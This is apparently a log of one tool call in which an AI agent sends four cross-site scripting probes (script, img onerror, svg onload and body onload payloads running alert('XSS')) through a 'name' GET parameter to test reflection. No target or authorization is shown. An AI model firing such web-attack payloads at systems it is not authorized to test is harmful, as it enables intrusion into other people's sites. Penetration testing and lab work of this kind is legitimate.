# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 4个payload并行探测name参数反射行为

## Params

```json
{"@action":"tool_compose","human_readable_thought":"4个payload并行探测name参数反射行为","identifier":"four_payload_xss_probe","tool_compose_payload":"[{\"call_id\":\"p1\",\"tool_name\":\"do_http_request\",\"call_intent\":\"payload1: \u003cscript\u003ealert('XSS')\u003c/script\u003e 通过GET参数name提交，观察服务端是否保留script标签\",\"depends_on\":[]},{\"call_id\":\"p2\",\"tool_name\":\"do_http_request\",\"call_intent\":\"payload2: \u003cimg src=x onerror=alert('XSS')\u003e 通过GET参数name提交，观察img/onerror是否保留\",\"depends_on\":[]},{\"call_id\":\"p3\",\"tool_name\":\"do_http_request\",\"call_intent\":\"payload3: \u003csvg onload=alert('XSS')\u003e 通过GET参数name提交，观察svg/onload是否保留\",\"depends_on\":[]},{\"call_id\":\"p4\",\"tool_name\":\"do_http_request\",\"call_intent\":\"payload4: \u003cbody onload=alert('XSS')\u003e 通过GET参数name提交，观察body/onload是否保留\",\"depends_on\":[]}]"}
```

